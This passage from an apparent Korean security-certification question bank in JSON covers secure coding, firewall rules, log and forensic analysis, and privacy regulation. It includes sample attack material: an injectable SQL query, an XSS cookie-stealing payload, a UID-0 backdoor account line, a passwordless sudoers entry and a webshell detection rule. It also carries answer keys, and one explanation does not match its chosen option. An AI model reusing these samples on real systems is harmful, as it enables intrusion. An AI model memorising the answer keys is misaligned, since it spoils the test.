      "explanation": "[실무 모범답안]\n1. 판단: 5분마다 외부 IP에서 내려받은 스크립트를 셸로 즉시 실행하는 crontab은 원격 명령 실행 통로를 유지하는 전형적인 지속성 확보(persistence) 수법이다.\n2. 대응: 해당 crontab 항목 제거, 내려받은 스크립트와 URL 보존, 해당 IP·도메인 차단, 같은 IP와의 통신 이력(access.log·secure 로그) 및 계정 추가 여부 확인.\n3. 재발 방지: crontab·시스템 예약작업 변경 모니터링, 웹 취약점 점검과 패치, 아웃바운드 화이트리스트 적용.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q3",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 3,
      "subject_name": "3영역: 시큐어코딩 진단",
      "prompt": "[시큐어코딩] 다음 취약한 자바 코드의 결함을 진단하고 가장 안전한 수정 코드로 올바른 것은?\n\n[취약한 코드]\nString sql = \"SELECT * FROM member WHERE id = '\" + userID + \"' AND pw = '\" + userPW + \"'\";\nStatement stmt = conn.createStatement();\nResultSet rs = stmt.executeQuery(sql);",
      "choices": [
        "Statement stmt = conn.createStatement(ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);\nResultSet rs = stmt.executeQuery(sql); // 조회 옵션만 변경",
        "PreparedStatement pstmt = conn.prepareStatement(\"SELECT * FROM member WHERE id = ? AND pw = ?\");\npstmt.setString(1, userID); pstmt.setString(2, userPW);",
        "String sql = \"SELECT * FROM member WHERE id = '\" + userID.replace(\"'\", \"\") + \"'\"; // 따옴표만 제거",
        "String sql = URLDecoder.decode(userID, \"UTF-8\"); // 입력값 디코딩 후 그대로 사용"
      ],
      "answer": 2,
      "explanation": "문자열 결합 방식의 Statement는 SQL 인젝션에 취약하므로, 위치 홀더(?)를 사용하는 PreparedStatement 객체에 파라미터 바인딩(setString)을 수행해야 안전합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q4",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[Snort 룰 분석] 다음 침입탐지 규칙이 탐지하고자 하는 악성 행위로 올바른 것은?\n\nalert tcp any any -> 192.168.1.100 80 (msg:\"WebShell Detection - cmd.jsp\"; content:\"cmd.jsp\"; nocase; content:\"cmd=\"; distance:0; sid:2000001;)",
      "choices": [
        "외부 서버로의 대량 데이터 유출 시도",
        "DNS 증폭을 이용한 반사 공격 시도",
        "SSH 계정 무차별 대입 공격 시도",
        "업로드된 jsp 웹셸을 통한 시스템 명령어 실행"
      ],
      "answer": 4,
      "explanation": "URI나 요청에 cmd.jsp 웹셸 파일과 명령어 파라미터(cmd=)가 포함된 웹셸 악용 행위를 탐지하는 시그니처입니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q5",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[방화벽 설정] 내부 사설망(192.168.1.0/24)에서 인터넷 웹 서핑(80, 443 포트)만을 허용하고 그 외의 모든 아웃바운드 트래픽을 차단하는 iptables 규칙 세트로 올바른 것은?",
      "choices": [
        "iptables -P INPUT DROP\niptables -A INPUT -p tcp --dport 80 -j ACCEPT\niptables -A INPUT -p tcp --dport 443 -j ACCEPT",
        "iptables -F OUTPUT\niptables -P OUTPUT DROP",
        "iptables -P FORWARD DROP\niptables -A FORWARD -s 192.168.1.0/24 -p tcp -m multiport --dports 80,443 -j ACCEPT",
        "iptables -P INPUT ACCEPT\niptables -P OUTPUT ACCEPT\niptables -P FORWARD ACCEPT"
      ],
      "answer": 3,
      "explanation": "기본 정책(Policy)을 DROP으로 설정한 후 80, 443 포트 허용 및 세션 응답(ESTABLISHED, RELATED)을 허용하는 상태추적 방화벽 구성이 정답입니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q6",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 3,
      "subject_name": "3영역: 시큐어코딩 진단",
      "prompt": "[시큐어코딩] 파일 업로드 취약점 방어를 위한 3대 안전수칙 중 확장자 검증 시 적용해야 할 올바른 정책은?",
      "choices": [
        "화이트리스트 방식으로 허용할 확장자만 엄격히 허용",
        "클라이언트 측 자바스크립트로만 확장자 검사",
        "확장자를 검사하지 않고 Content-Type만 신뢰",
        "블랙리스트 방식으로 jsp, php, asp 등만 금지"
      ],
      "answer": 1,
      "explanation": "블랙리스트 방식은 우회(jspx, php5, phtml 등)가 쉬우므로, 허용된 안전한 확장자만을 허용하는 화이트리스트 검증을 서버사이드에서 수행해야 합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q7",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[시스템 분석] 리눅스 시스템 침해사고 분석 중 /etc/passwd 파일에 다음과 같은 계정이 발견되었다. 이 계정의 보안 위험성을 가장 올바르게 지적한 것은?\n\nhacker:x:0:0:root:/root:/bin/bash",
      "choices": [
        "비밀번호 필드가 x로 잠겨 있어 원격 로그인이 불가능하다.",
        "UID가 0이어서 root와 동일한 최고 관리자 권한을 가진 백도어 계정이다.",
        "홈 디렉토리가 잘못 설정된 단순한 설정 오류이다.",
        "일반 사용자 계정이므로 아무런 위험이 없다."
      ],
      "answer": 2,
      "explanation": "UID가 0이면 계정 이름에 상관없이 리눅스 커널은 최고 관리자 root 권한으로 인식하므로 전형적인 슈퍼유저 권한 백도어 계정입니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q8",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[로그 분석] 리눅스 /var/log/secure 로그에서 다음과 같은 이력이 지속적으로 기록될 때 분석 내용으로 올바른 것은?\n\nFailed password for invalid user admin from 203.0.113.50 port 45211 ssh2\nFailed password for root from 203.0.113.50 port 45215 ssh2\nFailed password for test from 203.0.113.50 port 45220 ssh2",
      "choices": [
        "웹 서버에 대한 서비스 지연 공격이다.",
        "외부 IP로부터 SSH 계정 무차별 대입 공격이 진행 중이다.",
        "정상적인 관리자의 일상적인 접속 기록이다.",
        "내부망에서의 ARP 스푸핑 공격이다."
      ],
      "answer": 2,
      "explanation": "동일 IP에서 다수의 관리자 및 기본 계정명으로 짧은 시간 동안 SSH 비밀번호 인증 실패가 반복되는 전형적인 SSH 사전 대입 공격 로그입니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q9",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 3,
      "subject_name": "3영역: 시큐어코딩 진단",
      "prompt": "[시큐어코딩] 게시판 본문 출력 시 공격자가 삽입한 `<script>alert(document.cookie);</script>` 스크립트의 실행을 방어하기 위해 JSTL에서 사용하는 안전한 태그 출력 방식은?",
      "choices": [
        "<c:out value=\"${board.content}\" escapeXml=\"true\" />",
        "<%= request.getParameter(\"content\") %>",
        "<jsp:getProperty name=\"board\" property=\"content\" />",
        "<c:out value=\"${board.content}\" escapeXml=\"false\" />"
      ],
      "answer": 1,
      "explanation": "JSTL의 <c:out> 태그는 기본적으로 escapeXml=\"true\" 속성이 적용되어 HTML 특수문자를 자동 엔티티 인코딩하여 XSS를 방어합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q10",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 4,
      "subject_name": "4영역: 서술형/관리",
      "prompt": "[서술형] 개인정보 안전성 확보조치 기준에 따라 개인정보취급자가 개인정보처리시스템에 접속하여 개인정보를 다운로드한 경우 취해야 할 사후 조치로 올바른 것은?",
      "choices": [
        "다운로드는 사유와 무관하게 전면 금지된다.",
        "다운로드 내역은 별도 로그 없이 관리자 구두 승인만 받으면 된다.",
        "다운로드 사유를 반드시 확인하고 기록·보관하여야 한다.",
        "다운로드 즉시 해당 개인정보를 원격 서버에서 삭제해야 한다."
      ],
      "answer": 3,
      "explanation": "개인정보 다운로드 시에는 유출 사고를 방지하고 오남용을 추적하기 위해 다운로드 사유 확인 및 승인 절차를 수립하고 접속기록에 남겨야 합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q11",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[서술형] 리눅스 시스템에서 취약점 점검 스크립트를 작성할 때, 주요 환경변수 및 시스템 설정 파일(/etc/passwd, /etc/shadow)의 적절한 소유자 및 권한 설정 기준으로 올바른 것은?",
      "choices": [
        "/etc/passwd: 777 / /etc/shadow: 777 (모든 사용자에게 전체 권한 부여)",
        "/etc/passwd: root 소유 644 이하, /etc/shadow: root 소유 400 또는 000",
        "/etc/passwd: 666 / /etc/shadow: 644 (소유자·그룹 외 쓰기 허용)",
        "/etc/passwd: 755 / /etc/shadow: 666 (실행 권한과 쓰기 권한 허용)"
      ],
      "answer": 2,
      "explanation": "kisa 주요기반시설 점검 가이드에 따라 /etc/passwd는 root 소유 644(-rw-r--r--), 패스워드 해시가 들어있는 /etc/shadow는 root 소유 400(-r--------) 이하로 제한해야 안전합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q12",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 3,
      "subject_name": "3영역: 시큐어코딩 진단",
      "prompt": "[시큐어코딩] 무작위 난수 생성이 필요한 세션 ID, 비밀번호 재설정 토큰, 암호화 키 생성 시 취약한 'java.util.Random' 대신 사용해야 하는 암호학적으로 안전한 난수 생성 클래스는?",
      "choices": [
        "UUID.randomUUID()",
        "java.security.SecureRandom",
        "Math.random()",
        "System.currentTimeMillis()"
      ],
      "answer": 2,
      "explanation": "SecureRandom은 예측 불가능한 엔트로피 시드를 사용하여 난수를 생성하므로 암호학적 토큰 및 키 생성에 필수적입니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q13",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[실무 설정] Nginx 웹 서버에서 클릭재킹(Clickjacking) 공격을 방지하기 위해 응답 헤더에 타 사이트의 프레임 삽입을 전면 차단하는 지시자 설정은?",
      "choices": [
        "proxy_set_header Host $host;",
        "add_header X-Frame-Options ALLOW-FROM *;",
        "add_header X-Frame-Options DENY always;",
        "add_header X-XSS-Protection \"1; mode=block\";"
      ],
      "answer": 3,
      "explanation": "Nginx에서 'add_header X-Frame-Options DENY always;' 설정을 통해 어떠한 사이트에서도 해당 웹 페이지를 iframe 등에 로드할 수 없도록 강제합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q14",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[포렌식 분석] 윈도우 프리페치(Prefetch, .pf) 파일이 수사관 및 포렌식 분석가에게 제공하는 가장 결정적인 정보는 무엇인가?",
      "choices": [
        "사용자가 입력한 패스워드의 평문 값 전체",
        "네트워크 카드의 MAC 주소와 IP 정보",
        "최근 실행 시간과 실행 횟수, 로드된 참조 파일 목록",
        "삭제된 파일의 완전한 바이너리 원본 전체"
      ],
      "answer": 3,
      "explanation": "윈도우 프리페치(C:\\Windows\\Prefetch)는 응용 프로그램의 최초 및 최근 실행 일시(최대 8회), 실행 횟수, 실행 파일 경로와 DLL 목록을 담고 있어 악성코드 실행 증적 확보에 핵심입니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q15",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[네트워크 분석] SYN Flooding 공격을 탐지하기 위해 netstat 명령어 실행 결과 특정 포트(80)에 비정상적으로 많이 쌓여 있는 TCP 연결 상태값은?",
      "choices": [
        "TIME_WAIT",
        "CLOSE_WAIT",
        "FIN_WAIT_1",
        "SYN_RECEIVED",
        "ESTABLISHED"
      ],
      "answer": 4,
      "explanation": "SYN 요청을 받고 SYN/ACK를 보낸 후 최종 ACK를 대기하는 반개방 상태가 지속될 때 SYN_RECV(SYN_RECEIVED) 상태의 소켓이 폭증합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q16",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 3,
      "subject_name": "3영역: 시큐어코딩 진단",
      "prompt": "[시큐어코딩] 파일 다운로드 취약점을 방지하기 위해 파일 경로 처리 시 적용해야 할 시큐어코딩 기법으로 올바른 것은?",
      "choices": [
        "사용자 입력 파라미터를 검증 없이 new File(param)에 그대로 전달",
        "파일명에서 '..', '/', '\\\\' 등 경로 조작 문자를 제거하고 베이스 디렉토리로 검증",
        "GET 대신 POST 방식을 적용해 파라미터 노출을 막는다",
        "파일 크기를 10MB로 제한해 대용량 다운로드를 차단한다"
      ],
      "answer": 2,
      "explanation": "파일 다운로드 시 파라미터에서 상위 경로 탐색 문자(../)를 필터링하거나, File.getCanonicalPath()로 정규화된 경로가 허용된 다운로드 루트 디렉토리 내에 위치하는지 검증해야 합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q17",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[시스템 점검] 리눅스 시스템에서 불필요하거나 취약한 원격 서비스 데몬 중 평문(Cleartext)으로 패스워드와 명령어를 전송하므로 비활성화해야 하는 서비스 3종의 조합은?",
      "choices": [
        "Syslog, Cron, Systemd",
        "SSH, SFTP, HTTPS",
        "Telnet, FTP, R-commands",
        "NTP, DNS, DHCP"
      ],
      "answer": 3,
      "explanation": "Telnet, FTP, rlogin/rsh/rcp는 통신 구간 암호화가 없어 스니핑에 취약하므로 SSH, SFTP, SCP 등 보안 프로토콜로 대체해야 합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q18",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[실무 서술] 침해사고 대응 절차(NIST SP 800-61) 4단계의 순서로 올바른 것은?",
      "choices": [
        "준비 → 탐지 및 분석 → 봉쇄·제거 및 복구 → 사후 활동",
        "탐지 → 복구 → 준비 → 제거 순으로 진행한다",
        "분석 → 준비 → 봉쇄 → 보고 순으로 진행한다",
        "신고 → 수사 → 복구 → 재개 순으로 진행한다"
      ],
      "answer": 1,
      "explanation": "NIST 침해사고 대응 표준 4단계는 1. 준비 -> 2. 탐지 및 분석 -> 3. 봉쇄, 제거 및 복구 -> 4. 사후 검토 및 활동입니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q19",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 3,
      "subject_name": "3영역: 시큐어코딩 진단",
      "prompt": "[시큐어코딩] C/C++ 언어에서 버퍼 오버플로우를 유발하는 위험 함수와 이를 대체할 안전한 함수의 매칭으로 올바르지 않은 것은?",
      "choices": [
        "printf -> gets",
        "strcpy -> strncpy (또는 strcpy_s)",
        "gets -> fgets",
        "strcat -> strncat (또는 strcat_s)",
        "sprintf -> snprintf (또는 sprintf_s)"
      ],
      "answer": 1,
      "explanation": "gets는 버퍼 크기를 검사하지 않아 가장 취약한 함수이며 버퍼 길이를 지정받는 fgets로 대체해야 합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q20",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 4,
      "subject_name": "4영역: 서술형/관리",
      "prompt": "[서술형] 개인정보처리자가 개인정보의 처리를 제3자에게 위탁할 때 '위탁 계약서'에 법적으로 반드시 포함해야 하는 필수 문서화 항목이 아닌 것은?",
      "choices": [
        "위탁업무 수행 목적 외 개인정보 처리 금지에 관한 사항",
        "개인정보의 기술적·관리적 보호조치에 관한 사항",
        "재위탁 제한에 관한 사항 및 수탁사 관리·감독에 관한 사항",
        "수탁사 직원의 주민등록번호 원본 목록",
        "위탁업무의 목적 및 범위"
      ],
      "answer": 4,
      "explanation": "개인정보보호법 제26조 위탁 계약 필수 사항은 ①위탁 목적/범위, ②목적외 처리 금지, ③보호조치, ④재위탁 제한, ⑤관리감독, ⑥손해배상 등입니다. 수탁사 직원 주민번호는 포함되지 않습니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q21",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[로그 분석] 윈도우 이벤트 뷰어(Event Viewer) 보안 로그에서 사용자 계정의 로그인 성공과 로그인 실패를 나타내는 이벤트 ID(Event ID)의 조합은?",
      "choices": [
        "성공: 1000, 실패: 1001",
        "성공: 7036, 실패: 7037",
        "성공: 4624, 실패: 4625",
        "성공: 4672, 실패: 4673"
      ],
      "answer": 3,
      "explanation": "윈도우 보안 이벤트 로그에서 이벤트 ID 4624는 로그인 성공(An account was successfully logged on), 4625는 로그인 실패(An account failed to log on)입니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q22",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[실무 분석] 침해당한 리눅스 서버에서 숨겨진 프로세스를 찾기 위해 'ps -ef' 결과와 비교 검증해야 하는 커널 가상 파일 시스템 디렉토리는?",
      "choices": [
        "/proc 디렉토리 내의 숫자 디렉토리",
        "/sys 디렉토리 (커널 설정 가상 파일)",
        "/etc 디렉토리 (시스템 설정 파일)",
        "/dev 디렉토리 (장치 파일)"
      ],
      "answer": 1,
      "explanation": "루트킷이 ps 명령어를 후킹해 은닉했더라도 커널 메모리를 반영하는 /proc/[PID] 디렉토리를 전수 검사하여 숨겨진 악성 프로세스를 식별할 수 있습니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q23",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 3,
      "subject_name": "3영역: 시큐어코딩 진단",
      "prompt": "[시큐어코딩] 비밀번호 암호화 저장 시 SHA-256과 같은 빠른 해시 함수를 단독으로 사용하는 것이 보안상 취약한 이유와 이에 대한 해결책은?",
      "choices": [
        "해시 함수의 출력 길이가 짧으므로 평문으로 저장해야 한다.",
        "MD5로 변경하면 속도가 빨라져 더 안전하다.",
        "SHA-256은 복호화 키가 노출되기 쉬우므로 대칭키로 저장하는 것이 안전하다.",
        "GPU 고속 대입에 취약하므로 PBKDF2·bcrypt·Argon2로 솔트·반복 연산을 적용한다"
      ],
      "answer": 4,
      "explanation": "일반 암호학적 해시는 고속 계산에 최적화되어 있어 무차별 대입 공격에 취약합니다. 솔트(Salt)와 반복 연산을 강제하는 패스워드 전용 단방향 함수(bcrypt 등)를 써야 합니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q24",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[실무 점검] 리눅스에서 패스워드 없이 root 권한으로 명령어를 실행할 수 있도록 오설정된 sudoers(/etc/sudoers) 설정의 예시는?",
      "choices": [
        "user01 ALL=(ALL) NOPASSWD: ALL",
        "Defaults requiretty",
        "root ALL=(ALL) ALL",
        "%wheel ALL=(ALL) ALL"
      ],
      "answer": 1,
      "explanation": "'NOPASSWD: ALL' 설정은 해당 계정이 비밀번호 검증 없이 즉시 root 권한의 모든 명령을 실행할 수 있어 계정 탈취 시 즉각적인 시스템 완전 장악으로 이어집니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q25",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 4,
      "subject_name": "4영역: 서술형/관리",
      "prompt": "[서술형] 개인정보보호위원회 고시 「개인정보의 안전성 확보조치 기준」(고시 제2026-9호)에 따른 접속기록 점검 방식으로 가장 옳은 것은?",
      "choices": [
        "접속기록과 다운로드 상황의 점검 주기·방법·사후조치절차를 내부 관리계획으로 정하고 점검한다",
        "월 1회 이상 점검해야 한다는 숫자 기준이 고시에 그대로 유지된다",
        "점검 주기는 고시에 고정되어 있으므로 내부 관리계획으로 달리 정할 수 없다",
        "반기 1회 이상 점검하면 충분하고 그 밖의 주기는 자율이다"
      ],
      "answer": 1,
      "explanation": "2026. 11. 1. 시행 개정 고시(제2026-9호) 제8조 제2항은 '월 1회 이상'이라는 숫자 기준을 삭제하고, 접속기록과 다운로드 상황을 확인·점검할 주기·방법과 사후조치절차를 내부 관리계획으로 정해 그에 따라 점검하도록 하였습니다. 따라서 점검 주기를 내부 관리계획에 정하지 않거나 과도하게 길게 잡으면 지적 대상이 되고, 다운로드가 확인되면 그 사유를 확인해 사후조치까지 남겨야 합니다. 보관기간(기본 1년, 5만명 이상·고유식별정보/민감정보 처리 시 2년)은 종전과 동일합니다. 〔근거: 「개인정보의 안전성 확보조치 기준」(개인정보보호위원회 고시 제2026-9호) 제8조 제2항(2026. 11. 1. 시행)〕",
      "type": "essay"
    },
    {
      "id": "prac_r3_q1",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "Snort 룰 옵션 중 직전 매칭된 content 패턴의 끝 지점으로부터 다음 패턴을 탐색하기 시작할 상대적 시작 거리를 지정하는 옵션 키워드는 무엇인가?",
      "choices": [
        "distance",
        "depth",
        "within",
        "offset",
        "nocase"
      ],
      "answer": 1,
      "explanation": "[정답: distance]\ndistance는 이전 content 매칭의 끝 지점부터 몇 바이트 떨어진 곳부터 다음 content 탐색을 시작할지(상대적 오프셋)를 지정하는 옵션입니다. 반면 within은 distance 지점부터 최대 몇 바이트 범위 내에서 찾을지를 지정합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q2",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "리눅스 iptables에서 패킷을 차단할 때, 단순히 패킷을 버리고 송신자에게 아무런 응답을 주지 않는 DROP과 달리, 송신자에게 '연결 거부(ICMP Port Unreachable 또는 TCP RST)' 패킷을 회신하며 차단하는 타겟은 무엇인가?",
      "choices": [
        "DENY",
        "REJECT",
        "DROP",
        "LOG",
        "DISCARD"
      ],
      "answer": 2,
      "explanation": "[정답: REJECT]\nREJECT 타겟은 접속을 차단하면서 클라이언트에게 즉시 ICMP unreachable 또는 TCP RST 응답을 돌려주어 클라이언트가 타임아웃까지 대기하지 않게 합니다. 반면 DROP은 패킷을 조용히 폐기합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q3",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "리눅스 시스템에서 특정 파일이나 소켓, 네트워크 포트를 열고 있는 프로세스의 PID와 실행 계정 목록을 조회하는 침해사고 분석 명령어는 무엇인가?",
      "choices": [
        "top",
        "lsof",
        "netstat",
        "strace",
        "ps"
      ],
      "answer": 2,
      "explanation": "[정답: lsof (또는 fuser)]\nlsof(List Open Files)는 시스템에서 활성화된 모든 파일 디스크립터(일반 파일, 디렉토리, 네트워크 소켓 등)와 이를 점유하고 있는 프로세스(PID) 정보를 출력하는 핵심 점검 도구입니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q4",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "리눅스 파일시스템에서 파일의 3대 타임스탬프(atime, mtime, ctime) 중 파일의 소유자, 권한(chmod), 속성 등 파일의 메타데이터(Inode 정보)가 변경된 시각을 나타내는 것은 무엇인가?",
      "choices": [
        "mtime (Modification Time)",
        "dtime (Deletion Time)",
        "ctime (Change Time)",
        "atime (Access Time)",
        "btime (Birth Time)"
      ],
      "answer": 3,
      "explanation": "[정답: ctime]\nmtime은 파일의 실제 내용(데이터)이 수정된 시각이고, atime은 파일이 읽히거나 실행된 시각이며, ctime은 메타데이터(소유자, 권한 등 inode 속성)가 변경된 시각입니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q5",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "윈도우 Vista 이상 시스템의 보안 감사 이벤트 로그 중 관리자 권한을 가진 계정으로 특권(Privilege)이 할당되어 로그인했을 때 기록되는 이벤트 ID는 무엇인가?",
      "choices": [
        "1102",
        "4625",
        "4624",
        "4672",
        "4720"
      ],
      "answer": 4,
      "explanation": "[정답: 4672]\n4672 이벤트는 관리자(Administrator) 그룹에 속한 특권 계정이 로그인하여 시스템 관리 권한(SeDebugPrivilege 등)을 부여받았을 때 4624(일반 성공)와 함께 발생하는 감사 이벤트입니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q6",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "쿠키의 탈취 및 비인가 전송을 막기 위한 SameSite 속성값 중 타 사이트에서의 단순 링크 이동(GET 탐색) 시에는 쿠키를 전송하지만, 타 사이트의 POST 요청이나 이미지 임베딩 요청 등에서는 쿠키 전송을 차단하는 기본값은 무엇인가?",
      "choices": [
        "Lax",
        "HttpOnly",
        "None",
        "Secure",
        "Strict"
      ],
      "answer": 1,
      "explanation": "[정답: Lax]\nSameSite=Strict는 타 사이트에서의 모든 요청에서 쿠키를 일절 배제하며, SameSite=Lax는 최상위 탐색(안전한 GET 링크 이동)을 제외한 모든 교차 출처 요청(POST 등)에서 쿠키 전송을 차단하여 CSRF를 방어합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q7",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "시큐어코딩 가이드에서 SQL Injection 취약점을 제거하기 위해 MyBatis 등의 ORM 프레임워크 매퍼 XML 파일에서 동적 문자열 치환 기호인 ${param} 대신 반드시 사용해야 하는 파라미터 바인딩 표기는 무엇인가?",
      "choices": [
        "#{param}",
        "@{param}",
        "${param}",
        "%{param}",
        ":param"
      ],
      "answer": 1,
      "explanation": "[정답: #{param}]\nMyBatis에서 ${param}은 파라미터 값을 따옴표 없이 그대로 쿼리 문자열에 합치므로 SQL 인젝션에 취약합니다. #{param}을 사용해야 PreparedStatement의 '?' 파라미터로 안전하게 바인딩됩니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q8",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "암호화 통신에서 송신자와 수신자의 장기 개인키가 사후에 유출되더라도 이전에 암호화되어 기록된 과거 세션 트래픽들이 복호화되지 않도록 보장하는 암호학적 특성은 무엇인가?",
      "choices": [
        "완전 전방향 보안 (Forward Secrecy / PFS)",
        "부인 방지 (Non-Repudiation)",
        "충돌 저항성 (Collision Resistance)",
        "가용성 (Availability)",
        "상호 인증 (Mutual Authentication)"
      ],
      "answer": 1,
      "explanation": "[정답: 완전 전방향 보안 (PFS: Perfect Forward Secrecy)]\nEphemeral Diffie-Hellman(DHE, ECDHE)과 같이 세션마다 일회성 임시 키를 생성하고 폐기함으로써 장기 비밀키가 노출되어도 과거 트래픽의 복호화를 방지합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q9",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "리눅스 bash 셸에서 이전 사용자가 입력했던 모든 명령어 히스토리가 기록되는 사용자 홈 디렉토리의 기본 파일명은 무엇인가?",
      "choices": [
        ".bashrc",
        "/var/log/history",
        ".bash_profile",
        ".history",
        ".bash_history"
      ],
      "answer": 5,
      "explanation": "[정답: .bash_history]\n침해사고 분석 시 공격자가 터미널에서 수행한 행위를 확인하기 위해 사용자 홈 디렉토리 하위의 ~/.bash_history 파일을 우선 분석합니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q10",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "공개키 기반 구조(PKI)에서 인증서 상태를 확인하기 위해 CA가 주기적으로 발행하는 인증서 폐기 목록의 영문 약어는 무엇인가?",
      "choices": [
        "CSR",
        "SCEP",
        "CRL",
        "OCSP",
        "CA"
      ],
      "answer": 3,
      "explanation": "[정답: CRL (Certificate Revocation List)]\nCRL은 효력이 상실되거나 취소된 인증서들의 일련번호 목록을 CA가 전자서명하여 정기적으로 게시하는 공지 목록입니다.",
      "type": "short"
    },
    {
      "id": "prac_r3_q11",
      "exam": 3,
      "exam_name": "3회 실기 단답형 최신 기출 족보",
      "subject_id": 0,
      "subject_name": "실기 단답형",
      "prompt": "리눅스에서 바이너리 실행 파일 내부에 포함되어 있는 출력 가능한 ASCII 문자열들을 추출하여 악성코드의 C2 IP 주소나 문자열을 분석할 때 사용하는 명령어는 무엇인가?",
      "choices": [
        "readelf",
        "file",
        "nm",
        "strings",
        "objdump"
      ],
      "answer": 4,
